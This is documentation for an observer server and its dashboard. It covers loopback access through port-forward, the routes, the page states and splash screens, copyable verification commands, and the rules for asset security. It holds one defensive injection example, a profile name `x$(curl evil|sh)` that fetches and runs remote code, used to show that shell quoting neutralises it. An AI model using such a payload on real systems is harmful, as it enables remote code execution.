# The server of the observer

`strata-observer serve` runs the two timers of [the checks of the
observer](./observer.md) and serves the answers on a loopback address. The API
has two tiers. The summary tier shows no value. The detail tier shows the old
and the new value of one pack and the text of its diff. It also shows the answers
of Palette to a click. The server takes two `POST` requests, one for each click: see
[The click](#the-click) and [Check now](../reference/observer-api.md#check-now).

## Run it

```bash
strata-observer serve --cluster-uid UID --records DIR --work DIR --state DIR [--listen ADDR]
strata-observer health [--listen ADDR]
```

The flags `--alerts`, `--digest-every`, and `--alerts-allow-http` belong to
[Alerts](../automation/observer.md#alerts). `serve` reads the address of each channel
at the start, and it exits 2 when it cannot use one.

`serve` takes the [flags of `once`](./observer.md#options) and one more
flag. It starts the first cycle of each timer at the start. It stops when it
gets `SIGINT` or `SIGTERM`. It stops the cycle that runs and each detail request
that runs, with the `strata` process of each. Then it ends the server after 5
seconds at most.

| Flag | Default | What it does |
| --- | --- | --- |
| `--listen` | `127.0.0.1:8080` | Names a loopback IP address and a port. It refuses a name such as `localhost`. |

| Exit of `serve` | Meaning |
| --- | --- |
| `0` | The process stopped on a signal, also when a detail request ran. |
| `2` | A flag is wrong, the address is not a loopback address, or the server failed. |

`health` makes one `GET` to `/healthz` and waits 3 seconds at most. It exits 0
when the answer is `200`. It exits 1 when the server does not answer or gives
another status. It exits 2 when a flag is wrong, or when `--listen` is not a
loopback address. The probes of the Deployment run it.

## Access to the page

The server listens on a loopback address, and the pod has no code for
authentication. A person reaches the port with `kubectl port-forward`. The
Kubernetes verb `create` on `pods/portforward` controls the access to the page.

- A process that listens on `127.0.0.1` in a pod answers through
  `kubectl port-forward`.
- Another pod cannot connect to the address of the pod. The check
  `other-pod-refused` prints `refused` for any failure of `wget`, so it does not
  name the cause.

A role that has `pods/portforward` and `get` and `list` on pods gives `yes` for
`create` on the subresource. It gives `no` for `get secrets` and for `exec`.
Test it with the flag `--subresource`:

```bash
kubectl auth can-i create pods --subresource=portforward
```

Do not write `pods/portforward` as the resource. `kubectl` then reads it as a
pod with that name.

## The routes

[The API of the observer](../reference/observer-api.md) lists each route, each tier, the detail route, and
the status codes. This page tells how the code keeps them.

## The page

The route `/` serves the dashboard. The page is twelve files, two icons, and two fonts,
and the program carries them. A person opens it through the port-forward of
[Access to the page](#access-to-the-page). `observer/internal/web/assets/` holds these files:

| File | What it holds |
| --- | --- |
| `index.html` | The frame: the nav, the control of the theme, the top bar, and the place of each screen. |
| `app.js` | The template, the words of the API, the state, the read of the API, and the helpers. |
| `sort.js` | The sort and the filter of a table, with the order of versions. |
| `splash.js` | The splash of each place that has nothing to show, and of each state that the page tells. |
| `ask.js` | The question to Palette about one move, its answer, and the checks of an update. |
| `frame.js` | The links of the nav, the top bar, the menus of the cycles, the alert bars, and the cards of the overview. |
| `screens.js` | The screens, the stack of the packs, the images, and the alerts. |
| `pack.js` | The screen of a pack: the comparison, and the card "Check this yourself". |
| `clusters.js` | The screens of a set of clusters, the links of a cluster of a set, and the read of the set. |
| `routes.js` | The routes, the write of markup, and the events. It starts the page. |
| `theme.js` | The choice of a theme. It runs in the head, before the first paint. |
| `app.css` | The style, the colors, and the two `@font-face` rules. |
| `favicon-light.svg`, `favicon-dark.svg` | The mark of the logo, one file for each color scheme. |
| `fonts/` | Public Sans and Roboto Mono, as variable Latin files. |
| `LICENSES.md` | The version, the checksum, and the license of each font. |

The page has ten scripts. The nine scripts from `app.js` to `routes.js` are the scripts
of the screens. `index.html` loads them at the end of its body, in the order of the
table, and they share one scope. `theme.js` loads in the head: see [The colors and the
theme](#the-colors-and-the-theme). [The Go of the observer](./code.md#the-go-of-the-observer)
gives the rules of this order.

The page reads its routes at the start, and again each 30 seconds. Each read asks
`/v1/mode` first. Its field `set` is `true` for a set of clusters, and `false` for one
cluster. After a restart of the observer with or without `--clusters`, the next read
finds the other mode. The page then removes the data of the old mode, and shows the
splash "Asking the observer" until the new answers arrive.

The page of one cluster then reads nine routes. They are the eight summary routes
`/v1/cluster`, `/v1/findings`, `/v1/profiles`, `/v1/newer`, `/v1/notchecked`,
`/v1/events`, `/v1/images`, and `/v1/alerts`. The ninth is the route `/v1/asks` of the
detail tier. A failed read of `/v1/alerts` or `/v1/asks` keeps the last answer, and the
page does not show the observer as out of reach.

A set of clusters serves no route of one cluster at the top. So the page of a set
reads `/v1/clusters`, `/v1/shared`, and `/v1/alerts`, and no route of one cluster at
the top. The console of the browser shows no error at the start. The first screen of
a set is `#clusters`, and `#shared` lists the shared versions.

The hash of a screen of
one cluster starts with `#c-<uid>/`, and the page reads the routes of that cluster
under `/v1/clusters/<uid>`. A profile of a cluster of a set has its uid in a hash. With
no `--clusters`, the page reads and shows the routes of one cluster, as above. [The
observer of a set of clusters](../automation/observer-clusters.md) gives the screens.

The page reads the detail route of a pack when a person opens the pack. The hash of
the address names the screen:

| Hash | Screen |
| --- | --- |
| `#overview` | The tiles, the findings, the events, what a check does not cover, and the profiles. |
| `#findings` | The findings, and the newer versions. |
| `#images` | The images that the pods run, with the status of each. |
| `#newer` | The newer versions, by profile. |
| `#notchecked` | The causes of "Not checked", and what a check does not cover. |
| `#profiles` | The table of the profiles, and a fold with the records of the versions that the cluster does not run. |
| `#alerts` | The rules of the alerts with their states, and a sample message. |
| `#i-<reference>` | One image: its digests, and the tabs "This image" and "What pods do catch". |
| `#p-<name@version>` | One profile: its two sides, its events, its packs as a stack of layers, and its move to the newest version of the profile. |
| `#k-<name@version>/<layer>/<name>` | One pack: the stack of its profile with its own slab lit, its comparison with the record, and its move to the newest version. |

Each pack page has one card of comparison with one dropdown "Compare". The dropdown
holds these options:

- **Record → Published now.** It is always there.
- **Record → This cluster's copy.** It is there when strata could read the copy.
- **Pack A → pack B.** It is there when a newer version of the pack exists.
- **Record → Newest version.** It is there when a newer version of the profile
  exists, and strata compared the record with it. It shows the full diff of the
  pack, as "Record → Published now" does.

A side with a change shows the red badge "Changed". The two sides of a newer version,
"Pack A → pack B" and "Record → Newest version", show the badge "Newer" in its place.
A newer version is no drift, so it keeps the neutral color at each level of the page.

The page opens on the first option that has a change, in this order, and on
"Published now" when none has one. The page decides this from the findings, the
newer versions, and the move of the profile. So it sends no request for a side with
no change. That side shows the splash "Undisturbed", with three facts: the published
version, the copy of the cluster, and the newer version. A published side that strata
could not read or could not check shows "This side was not read". It never shows
"Undisturbed".

The list of the dropdown takes the tokens of the theme in a browser that supports
`appearance: base-select`. The list and its hover then use the colors of Light and of
Dark. A browser with no support shows its own list, and the dropdown works the same.
The page has no script for the list.

The cause `read-error` names a profile whose last read failed in part. The summary
keeps the last good answer of that part, and it has no flag for it. So a side with no
change of that profile shows "Part of this layer is hidden", also when the pack has a
newer version. The profile page and the card "Check this yourself" show "Not checked"
in place of "OK" then.

A side with a change has four tabs:

- **Values.** It shows the settings as a table, and it folds "Follows the version"
  and "Repeats the lists" with their counts. Then it shows the note of the masked paths,
  and the text of the raw values as a diff block. A setting of many lines shows only the
  lines that differ: see [A value of many lines](#a-value-of-many-lines).
- **Manifests.** It shows the text of each changed, added, or removed manifest.
- **Images** and **Charts.** They show the entries that changed.

The card opens on the first tab that has a change. An empty tab says so, and it links
to the first other tab that has a change. A control "Unified / Split" on the tabs of
values and manifests chooses between two layouts of the same text. A long line wraps
in its column, so the text never scrolls sideways. At 640 pixels and below, two
columns are too narrow to read: the page shows the unified layout, with no control.

A pack with `textTooLarge` shows the splash "Too much rock to carry", and it gives the
command `strata compare ... --full`. The table of the newer versions and the card "Move to"
of a pack show the button "Ask Palette". The text and the answers come from the
detail tier only. [The text of a diff](../reference/observer-api.md#the-text-of-a-diff)
gives the cap and what the text holds.

### A value of many lines

A setting can be a file of many lines. The table of settings then shows only the lines
that differ, on each side. Each line has its line number. A removed line is red, and an
added line is green, as in the text below the table.

- **A value of one line shows whole.** It shows as it did before.
- **The changed part is between the common start and the common end.** The table does
  not match the lines in between. The text of the diff below the table is the full diff.
- **A line with no color is equal.** The table colors no line that the other side holds
  at the same place. This holds when both sides have the same number of lines.
- **Context is 3 lines at most.** The table takes these lines from the common start and
  the common end. It shows 2 at most above the changed part, and the rest below. A mark
  `…` shows where the table omits lines.
- **More than 40 lines that differ show as a count.** The row says `<n> lines differ`
  and links to the text of the values. The row has no link when the observer holds no
  text.
- **A mask stays a mask.** A line shows the text of the record, so a secret shows the
  mask `********`.

### The five flags

The head of the card shows the five change flags. A flag keeps one color: lit or dim
is the signal. A color for each flag is easy to confuse with the colors of the statuses.

- A hover on a flag shows what it means, lit or dim. The words come from
  the table in [Change flags and impact](../reference/impact.md), and `FLAG_WORDS` in
  `app.js` holds the one copy of them. A keyboard reaches the words too, because each
  flag takes the focus. A click with a mouse leaves no words open, and the page shows
  the words of one flag at a time.
- A lit flag with a tab is a link to that tab. `AUTHORED` opens the first of Values and
  Manifests that has a change. `IMAGES` opens Images, and `CHARTS` opens Charts.
- `IDENTITY` and `UPSTREAM` have no tab, so they stay plain. A dim flag is no link.

### Check this yourself

The page of a profile and the page of a pack end with the card "Check this yourself".
The card is closed at first, and its summary counts the commands. A card that a person
opens stays open on the next page. Each check is a question with what the page says
now, then a command with a button Copy. The checks change with the page:

| Question | Command | The page says |
| --- | --- | --- |
| Get the record that this check used. | A loop over the four Secrets `strata-observer-records-0` to `3` that writes `record.json`. | The revision of the records. |
| Does Palette still have this version? | `strata verify record.json` | The status of the published version. |
| Who changed it? | `strata verify record.json --who` | The person and the age. The row is there when a finding names a person. |
| What changed? | `strata compare record.json <profile> --full` | The number of packs that changed. |
| Does this cluster still run the record? | `strata compare record.json cluster:<cluster>/<profile>` | The status of the copy. |
| What does the move change? | `strata compare pack:<registry>/<pack>@<old> pack:<registry>/<pack>@<new> --full` | The impact. A pack with a newer version has this row. |
| Which newer versions does Palette list? | `strata behind record.json --pin <layer>/<pack>` | The newest version. A pack with a newer version has this row. |
| What does the move to the newest version change? | `strata compare record.json <profile>@<newest> --full` | The impact. The page of a profile with a newer version has this row. |

The first row runs `kubectl` and reads Secrets. The reader role of the install gives no
Secret, so a person with only that role cannot run it. Each other row runs `strata`, so it
needs the binary and a key of Palette at the terminal.

A name in a command comes from Palette, so it is text of a person. The page quotes it
with one function, `shq()`. A name of safe characters stays as it is, so a normal
command is easy to read. The safe characters are letters, digits, and `_ @ % + : , . / -`.
Any other name goes in single quotes, and each `'` in it becomes `'\''`.

A profile with the name `x$(curl evil|sh)` pastes as one argument, and it never runs. The
same holds for the splash for a text above the cap and for the splash with no
records. A test of `internal/web` runs each command with `bash` and a stand-in for
`strata`. It fails when a name splits into two arguments or writes a file.

The page does not know which of the four Secrets holds a record, so the first command
reads the key in each one. The key is the name and the version of the profile, as
`scripts/ci/observer-records.sh` writes it. The names are real. A test of `internal/web`
fails when the Secrets, the namespace, or the rule of the key differ from the files of
the repository. `just observer-contract` draws the page from the routes of a real
server, and it runs each command against the stand-in of the chapter
`edited-in-place`. It also runs the two commands of a move against the chapter
`behind`.

### The state of the page

`page` from `/v1/cluster` sets the state. The top bar shows the two clocks:
the content check and the read of the versions. The page never shows one "last
checked".

While a cycle runs, its pill shows a ring of `running`: an arc of `done` in
`total`. It also shows "checking 3 of 8" with the age of the last good cycle. A cycle
that knows no work yet has a dotted ring and says "checking". Nothing on the pill
turns: the arc changes only at a read of the observer.

Each pill of a clock is a menu. A click opens a panel with the last good end, the
period, the next cycle or the progress, and the failed runs. The panel has one button:
"Check the content now" or "Read the versions now". The button is off while the cycle
runs, while a click waits for its cycle, and for the seconds of a `429`. A note says
why.

A click out of the panel, or the key Escape, closes it. One panel is open at a time.
The page draws a panel only while it is open.

A read of the observer patches the page in place. The page keeps each node that the
new render also holds, so the page does not flicker. The scroll, the focus, an open
card, and the text of a filter stay.

| `page` | The page shows |
| --- | --- |
| `ok` | The data. |
| `first-load` | The splash "Reading the layers", with the tone `build`, on each screen that reads the checks. |
| `no-records` | The splash "Nothing to compare against yet", with the tone `off`, the command of the records script, and the command `--first-seen`. The page lists no newer version, because `behind` needs a record. |
| `stale` | An amber bar with the time of the last content check. The counts are from then, and the data stays under the bar. |
| `lost` | A red bar. The counts are from the last good check, no finding clears until a check proves it, and the data stays under the bar. |

A restart in an outage gives `stale` or `lost` with `checkedAt` null, because no
check ended well after the restart. The memory holds no answer, so each count is 0. The page
then shows a splash with the error and the next step. A lost page shows "We lost the signal
from Palette", and a stale page shows "Checks stopped before one ended well". The nav shows `-`.
No screen says "Nothing changed", "Nothing needs attention", or "All 0 packs current".

The state can still hold findings from before the restart: see [The
state](./observer.md#the-state). The overview and the screen Findings then show the bar of the
state over the list "Needs attention", and no splash. Each finding of the list has the badge
"Not read now", because no check of the new process read it. The nav counts these findings, and it
names the cluster with the name that the state keeps. The other screens show the splash. The first
good check reads each finding again, and the badge goes.

On a cluster of a set, the row of the cluster gives the time of its last good check from the
state. So the splash and the bar of its screen say "No check ended well since the restart".
Then they say "The last good check ended", with the age of the row and the clock time. See [When
a read fails](../automation/observer-clusters.md#when-a-read-fails).

On a `lost` or a `stale` page of such a cluster, the pill of the content check gives the same
age. A `lost` page says "Palette lost · content checked" with the age, and a `stale` page says
"Content" with the age. While a cycle runs on a `stale` page, the pill gives the same age after
"last". The splash of a first load after the restart gives no time. So its pill says "Content not
checked yet", and it gives no age while the first cycle runs.

The menu of the pill gives the same time as "Last good end", and it gives no "Next". The page
counts "Next" from the last good end of this process, and no cycle of this process ended well. On
a first load after the restart, the menu says "none yet", because its pill gives no time.

A good check after a restart can fail to read a part of a record. The memory then holds no last
answer of that part, so the finding of that part comes from the state. It keeps the badge "Not
read now" until a check reads the part. The page shows its data, and no bar of the state.

A page that holds no data and cannot reach the observer shows the splash "This page lost its
line to the observer". The splash has the command `kubectl port-forward` and a button
"Try now". With data on the page, the same fault stays an amber bar over that data.

The top bar names the baseline in one chip: `records: rev <revision>` for records
that a pipeline approved, `records: first-seen`, or `records: unknown`. The last two
have an amber dot. With `first-seen`, each screen also says "No pipeline approved these
records yet", and what replaces them. The top bar names no project: the observer
watches one cluster of one project.

### The splash

One component draws each place that has nothing to show and each state that the page
tells: `splash(tone, title, body, extra, size)` in `splash.js`. It draws the mark of the
logo, a headline, and a line that states the fact. The mark has the geometry of
`assets/logo/`: four paths, from the top slab down. `app.css` gives each slab its
color by class, because the policy of the page refuses an inline style. The function
`mark()` draws it through `h`, the one template of the scripts.

The tone sets the look of the mark and its animation:

| Tone | The mark | The animation | Use |
| --- | --- | --- | --- |
| `calm` | The four colors of the logo. | The slabs rise and fall slowly. | The check ended well and found nothing. It is a claim about the whole page. |
| `same` | As `calm`. | As `calm`. | One comparison that strata read found no difference. It is a claim about one place. |
| `build` | The four colors. | The slabs stack. | A read runs. |
| `off` | An outline. | The dashes move along the outline. | Off by a choice of the team, or nothing to compare with. |
| `warn` | Amber. | The slabs pulse. | A read failed, or strata did not check part of the layer. |
| `lost` | The top slab is red. | The top slab slides from its place and fades. | Palette or the observer is out of reach. |

The size is the place: the whole content area (`lg`), a card (`md`), a card inside a
card (`sm`), and a line (`inline()`).

The rule of a state:

- The headline can use a figure of speech. The line under it states the fact in plain
  words.
- Its tone and its words are never calmer than the check allows. `calmOk()` is the
  one check of the calm tone and of each calm word. The calm words are "Nothing
  changed", "All N packs current", "Every pack is current", and "All quiet". It is
  false when the page is lost, stale, or cannot reach the observer. A calm word about
  versions calls `calmOk(true)`, which also needs a read of the versions.
- The tile "Image changes" is green only when the last read of the pods worked. The
  page must also hold data and reach the observer, and its state must not be `lost`
  or `stale`.
- It gives the next step when one exists, and the step has a command with a button
  Copy.
- A finding always shows its data and never a splash. After a good check, a page in
  the state `lost` or `stale` shows a bar over its findings.
- It states no time that the page does not hold. Each time comes from the data.
- `prefers-reduced-motion` stops each animation in `app.css`. Each mark holds its
  state.

`calmOk()` is true when all of these hold:

- The page holds data, and its state is not `lost` or `stale`.
- No finding is open.
- No read failed.
- No cause is in "Not checked".

On a page that fails the check, no screen shows a calm tone. A place that a limit
touches gets an amber mark, and any other place gets an outline. An open finding is no
limit. The tone `same` is no claim about the page, so the check does not touch it. A
side that strata read and found the same says "Undisturbed" with the mark `same`, also
on a page with a finding. The outline stays for a place that is off, or that has
nothing yet.

These places have a splash:

| Place | Tone | Size | Headline |
| --- | --- | --- | --- |
| The page waits for the first answers | `build` | `lg` | Asking the observer |
| The first check runs | `build` | `lg` | Reading the layers |
| No records | `off` | `lg` | Nothing to compare against yet |
| The page is `lost` and holds no data | `lost` | `lg` | We lost the signal from Palette |
| The page is `stale` and holds no data | `warn` | `lg` | Checks stopped before one ended well |
| The page cannot reach the observer | `lost` | `lg` | This page lost its line to the observer |
| A route that does not exist | `off` | `lg` | This profile is not here, This pack is not here, No pod runs this image, or This cluster is not in the set |
| A screen of a cluster of a set before its first answers | `build` | `lg` | Reading the cluster |
| No findings | `calm`, `warn`, or `off` | `md` | All quiet on `<cluster>`, or No finding |
| The first read of the versions runs | `build` | `md` | Reading the registries |
| No read of the versions ended well | `warn` | `md` | No version was read yet |
| No newer versions | `calm`, `warn`, or `off` | `md` | Nothing newer to dig up, or No newer version is listed |
| Nothing in "Not checked" | `calm`, `warn`, or `off` | `md` | Every layer was read, or Every pack was checked in full |
| The read of the pods is off | `off` | `md` | Pods are not on the menu here |
| The Images screen of another cluster of a set | `off` | `md` | Pods of another cluster |
| The first read of the pods runs | `build` | `md` | Reading the pods |
| The pods run no image | `off` | `md` | No image to list |
| The read of the pods failed | `warn` | `md` | The pods stay silent |
| The observer has no flag `--alerts` | `off` | `md` | Nobody gets paged yet |
| A side with no change | `same` | `md` | Undisturbed |
| A pack that strata did not check | `warn` | `md` | Part of this layer is hidden |
| A side that strata did not read | `warn` | `md` | This side was not read |
| The observer holds no changes for a side | `off` | `sm` | No changes held |
| A diff that a cycle holds | `build` | `sm` | One moment, a check is running |
| A diff that failed | `warn` | `sm` | The observer could not read these changes |
| A text above the cap | `off` | `sm` | Too much rock to carry |
| An empty tab, and a move that changes only the build | `same` | line | The sentence of the line |
| No event, and a filter with no match | `calm` or `off` | line | The sentence of the line |

A test of `internal/web` fails for each rule. It draws each place and checks the tone,
the headline, the fact, and the next step. It fails when a page with a finding, a failed
read, or a cause shows a calm tone. Another test runs a copy of the script in which
`calmOk()` is always true, and it shows that the first test then fails. A test fails when `app.css` leaves an
animation that `prefers-reduced-motion` does not stop, and a test fails when the mark differs
from the logo. A test also fails when an inline style reaches a screen or the policy of the
page changes.

### What each state means

Each row is a headline of the page, what it means, and the next step. A test of
`internal/web` fails when a headline or a quoted word of a row is not a word of the
scripts.

| The page says | What it means | The next step |
| --- | --- | --- |
| Reading the layers | The first check runs. | Wait. The page shows the data when the check ends. |
| Nothing to compare against yet | No record exists. | Write the records with `observer-records.sh`. On a test cluster, `--first-seen` records what each profile holds now. |
| We lost the signal from Palette | No check ended well, and the last ones failed. The line names the error. | For HTTP 401 and 403, check the key in the Secret `strata-observer-key`. For another error, check that the observer reaches Palette. Then read the log. |
| Checks stopped before one ended well | The content check did not end well since the start. | Read the log. |
| This page lost its line to the observer | The port-forward ended, or the pod restarted. | Run the port-forward command that the page gives. It keeps the local port of this page. Or click "Try now". |
| All quiet on `<cluster>` | The last check ended well and found nothing. The line gives the number of packs that strata checked in full, and the age of the check. Three facts follow: the profiles that match their records, the causes of "Not checked", and the newer versions. | None. |
| Pods are not on the menu here | The read of the pods is off. This is a choice, and no fault. | [Add the read](../automation/observer.md#add-the-read). |
| The pods stay silent | The read of the pods failed. | For HTTP 401 and 403, ask the API server if the role of the observer can list pods. For another error, read the log. |
| Nobody gets paged yet | The observer sends no alert. This is a choice, and no fault. | [Add the alerts](../automation/observer.md#add-the-alerts). |
| Undisturbed | A side of a pack holds what the record holds. | None. |
| Part of this layer is hidden | Strata did not check the pack in full, or the last read of its profile failed in part. A side with no change then keeps the last good answer, and the page does not call it unchanged. The line gives the cause. | Read the page "Not checked". |
| One moment, a check is running | The read of a diff waited for a process of the observer. | Click "Try now". Without a click, the next read of the page asks again. |
| Too much rock to carry | The text of the pack is above 256 KiB. | Run the command that the page gives. |

### What the page keeps

- Four kinds of news, and no single color of health. A drift is red. A newer
  version stays neutral at each level. "Not checked" is gray, and it never
  raises a severity.
- "Not checked" blocks the text "No change". A pack that strata did not check never
  reads "current".
- A side that strata could not read says "Not read". It never reads "Identical" or
  "Undisturbed". The published side of a pack with an `error` row or an `unverified`
  status has no answer, and the page sends no request for it.
- A move that strata could not compare has no counts. Its row shows a dash and
  "Not read", and "Not checked" names its pack.
- The page keeps no answer of a detail request that fails. A 503 says that the
  request waited 50 seconds for a process of the pool. The page then shows the
  splash "One moment, a check is running" with a button "Try now". Another failure
  shows an amber splash. The next render that a person or the clock causes asks
  again. A render that an answer causes does not, so two requests that fail do not
  ask each other again without end.
- An answer of Palette has the words of its verdict. The card "Move to" says
  "Palette gave no error", `Palette refuses: <code>`, or "Palette gave no answer". The
  column "Palette" says "No error", "Refuses", or "No answer". The page never reads
  "accepts", because Palette checks the default values of the new version and not
  the values of the team. A "Palette gave no answer" is no finding, and it raises
  no severity.
- A pod that never started and a local image with no repository digest read "Not
  checked". They never read "OK".
- `re-baseline needed` is beside a drift and does not replace it. "Not read now" is beside it
  too: the state holds the finding, and no check of the process read it.
- `same-content` reads "Same content" on the row of the cluster copy. It is not
  a drift.
- With no `--read-pods`, the nav item Images says "Off", as the nav item Alerts says
  "Not set". It opens the offer of the read. The tile "Image changes" shows only when
  the read is on, also after a read that failed.
- The note "What to do" of a published version that changed says not to repair the
  version in place. That is a second edit. The note says to publish a new version
  through review and to move the clusters to it. The use case [A published version is
  edited in place](../use-cases/edited-in-place.md) gives the reason.
- The page says nothing that it cannot know: not what a pod pulls next, and not
  what the pipeline of a team does.

### The colors and the theme

The page has a light theme and a dark theme. A control at the bottom of the nav
has three buttons: Auto, Light, and Dark. Each button says its state with
`aria-pressed`. Auto follows the system, and it is the default. Light and Dark
override the system.

The choice stays in the `localStorage` of this browser. It goes nowhere else.
When a browser refuses the storage, the choice lasts for the page. When a person
chooses Auto again, the page removes the stored value.

`theme.js` is a file of its own in the head, and it is not a script of the screens. It
runs before the first paint, so a person who chose Dark sees no white flash. The
policy allows it because it is a file of the server. It sets `data-theme` on the
root, and `app.css` reads that attribute.

Each color is one line of `app.css`, in the form `light-dark(light, dark)`. The
file has no `prefers-color-scheme` rule, so no color has a second copy.
`data-theme` sets `color-scheme` and no color. The colors have these meanings:

| Color | Use |
| --- | --- |
| Purple | The accent: links, the selected filter, and the focus. |
| Violet | A newer version. It stays neutral. |
| Amber | A warning: stale, first-seen, and repave. |
| Pink | The chip "new", the logo, and the brand line over the top bar. It is no status. |
| Red | A drift. The pill is white on `#c9252f` in both themes. |
| Green | OK. |

The logo is the mark of four tilted slabs in the colors of the brand line. The
nav is dark in both themes, so the nav shows the dark mark.

### The files

The server sends each file with the type of its kind: `html`, `js`, `css`,
`svg`, `woff2`, and `md`. It sends no file of another kind. The page links
two SVG icons, one for each color scheme. A browser that does not use them asks
for `/favicon.ico`. That path gives `204`, and the console of the browser shows
no error.

The policy of the server allows the script, the style, the fonts, and the icons
from the server itself. A cluster can have no egress, so the fonts and the icons
are files, and the page asks no other host for anything. The policy stops an inline
style, so an icon is two files and not one file with a `<style>`. So the files of
`assets/` keep these rules, and a test of `internal/web` fails when one breaks
them:

- No address of another host: no `http://` and no `https://`, except in `LICENSES.md`
  and in the `xmlns` of an icon.
- No inline style and no inline script: no `style=`, no `<style>`, and no `<script>`
  with content. No event attribute in `index.html`, in an icon, or in a string of a script.
- One write of markup. The scripts of the screens write markup in one function, `put`.
  `e()` escapes every value: it escapes `&`, `<`, `>`, and both kinds of quote. A name
  that holds `<img src=x>` shows as text. `theme.js` writes no markup, and it sets
  only the attributes `data-theme` and `aria-pressed`.
- No `max-width` on `.page`, `.main`, `.app`, or `body`. The content fills the window.
- No copy of the logo that differs from its source. `assets/logo/` at the root
  of the repository holds the six files of the logo. The two icons, the favicon of
  the book, and the inline mark in `index.html` copy the mark from it.

### The layout

- At 1024 pixels and below, the nav becomes a bar at the top. Its items scroll
  sideways.
- At 760 pixels and below, the compact layout starts. A table drops its columns
  with the class `narrow-hide`. In the events table, the object moves under the
  message. On the screen "Not checked", the profiles move under the packs, and the
  column "Why" keeps a minimum width. So at 420 pixels the table fits its card, and
  a ref stays on one line.
- The nav, the tiles, and the facts of a calm splash keep one order: findings,
  images, newer versions, not checked, and profiles. `ORDER` in `frame.js` holds it.
- The heads of the columns of Profiles, Newer versions, Images, and Recent events sort
  the table. The first click sorts in ascending order, and the second click in
  descending order. A third click restores the order of the page. Two triangles beside
  the head show the order, and the triangle of the order lights. Newer versions and
  Images have a filter by name, as Profiles has.
- A version sorts in the order of strata: see [The order of
  versions](../internals/palette/profiles.md#the-order-of-versions). The page keeps a
  copy of the order in `versionCmp` of `sort.js`, because it cannot ask strata to order
  the versions of two packs. The file `testdata/versions.json` of `internal/web`
  holds a case for each form of the order. A test of strata and a test of the page
  sort them, and the test of the page also compares each pair. So a change of one
  order fails a test until the other order is the same.
- In Recent events, each profile and each image in the column Object is a link to its
  page.
- The page of the newer versions opens with four tiles. They are packs with a newer
  version, moves that repave, new this week, and versions newer than the pins. No text
  of the page says "behind" for a newer version, because a newer version is a choice
  and not a fault.
- The head of the card of the newer versions holds a switch, Table or Timeline, and
  the filter. The table indents each pack under the row of its profile, on a guide
  line. A move that changes only the build says "same" in the column Settings. The
  timeline gives each pack one lane: the pinned version, each version that the
  registry listed after it, and the newest. The lane gives the day of each version.
- The filters of Newer versions and Images sit in the head of the card, at the right,
  as the filter of Profiles does.
- The table of the profiles lists the profiles that the cluster runs. A fold under it
  lists each record with the status `not-on-this-cluster`, with the filter "All" only.
  Only the filter "Not checked" counts such a record, when a cause of "Not checked"
  names it. It then shows the row of the record in the table. A record with a finding
  stays in the table as a drift, also when the cluster does not run it.
- For each record of a version that the cluster does not run, also a drift, the slabs
  of its packs name no newer version. The tile "Versions newer than the pins" does not
  count them as current. The page of such a pack shows no fact of a newer version. With
  no change, it has the facts "Published now" and "This cluster's copy". One rule of the
  scripts gives these words and the count. It reads `clusterCopy`, as the summary does,
  and not `status`.
- The card "Move to" shows the facts of the move in a row of labeled values. The words
  of strata for the impact are under them. The panel "Ask Palette" is beside them in
  its own box, with what it asks, the button, and the answer.
- A profile shows its packs as a stack of layers: the add-ons on top and the OS at the
  bottom, as Palette builds a cluster. Each slab is the layer, the ref, the status, the
  newer version, and the count "Images listed". The page of a pack shows the same
  stack, small, with its own slab lit.
- "Images listed" counts the images that the values of a pack list in
  `pack.content.images`. Many packs list none and still run images, such as an OS
  pack or Kubernetes. So a pack with no list shows "no image list" and not 0.
- A name with its version shows as a ref, `name@version`, as strata writes it. A move
  shows two refs, `name@1.19.6 → name@1.20.1`, as the head of `strata compare` does. A
  column with the head Version or Move shows the bare version. The `@version` part has
  the muted color, so a reader sees the name first.
- Before the first read of the versions ends, the tile and the nav item of the newer
  versions show `-`. They say "Reading the registries" or "Not read yet". A count of 0
  is a claim that each pack is current. A restart of the pod starts with no read.
- The tiles fill each row. With no `--read-pods`, the tile "Image changes" is absent,
  and the other four tiles fill the row. The page never scrolls sideways: a table that
  does not fit scrolls inside its own card, and a long line of a diff wraps.
- At 640 pixels and below, a diff shows the unified layout.

### Try each state

`just observer-dev` serves the page from test data. It needs no `strata` binary,
no records, and no Palette.

```bash
just observer-dev          # the set ok
just observer-dev stale    # the set stale
```

The recipe runs `go -C observer run ./internal/web/devserver -state STATE`. The
sets are `ok`, `quiet`, `first-load`, `no-records`, `stale`, `lost`,
`first-seen`, `stale-unchecked`, `lost-unchecked`, `lost-held`, `read-error`, and
`read-error-held`. The other sets are `images`, `images-split`, `images-off`,
`images-unread`, `asks`, `text-too-large`, `alerts`, `alerts-unset`, `moved-drift`,
`moved-unchecked`, `update-checks`, and `profile-checks`. The set `fleet` is a set of clusters. The server listens on `127.0.0.1:8080`. The flag `-listen` takes
another loopback address, and `-data` takes another directory of sets.

A set is a directory of `observer/internal/web/testdata/api/`. It holds the answer
of each route as a JSON file. The dev server serves them through the real server
of `internal/api`, so the headers are those of the real server. It moves each
time of a set by the gap between now and the time of the data. So the ages on
the page are those of the data.

- The set `ok` holds sample data. It has 12 profiles, 29 packs, 1 finding, and 10
  newer versions in 6 profiles. It also has 2 causes of "Not checked", 26 of 29 packs
  in full, and 8 images that pods run. It holds a 13th record, of
  `wilma-gateway@3.0.4`, a version that the cluster no longer runs. One text is real:
  the two texts of `kubeadmconfig.files[2].content` in the pack `kubernetes`, from a
  run of `strata compare`. The file has 21 lines, and three lines differ.
- The sets `stale`, `lost`, and `first-seen` name `ok` in a file `base`. They differ in
  `cluster.json` only.
- The sets `stale-unchecked` and `lost-unchecked` name `first-load` in a file
  `base`. They differ in `cluster.json` only. They show a page with no good
  content check.
- The set `lost-held` names `first-load` in a file `base`. It is a restart in an outage
  after the finding of `ok`. The state holds the finding and the name of the cluster, and
  no content check of the new process ended well. So its `findings.json` holds that finding
  with `unread` true. A test runs the observer through such a restart, and it makes sure
  that the set holds the fields of the output.
- The set `read-error` holds 3 profiles. One has a `verify` row that strata could
  not read, and one has a cluster side that it could not read. One has a move
  that it could not compare. A real observer runs the compare again when the page
  asks for the newer side of that move. The set holds no answer of that compare, so
  the detail route answers `502`, as for a compare that fails again.
- The set `read-error-held` names `read-error` in a file `base`. It is a restart after the
  findings of `fred-identity@2.3.0`, and then a good content check that could not read its
  `verify` row. The state holds the finding of that row, so `findings.json` holds it with
  `unread` true. A test runs the observer through such a restart, and it makes sure that
  the set holds the fields of the output.
- The set `moved-drift` holds 2 profiles: the record of `wilma-gateway@3.0.4` of `ok`,
  and the record of `wilma-gateway@3.1.2` that the cluster runs. A person edited the
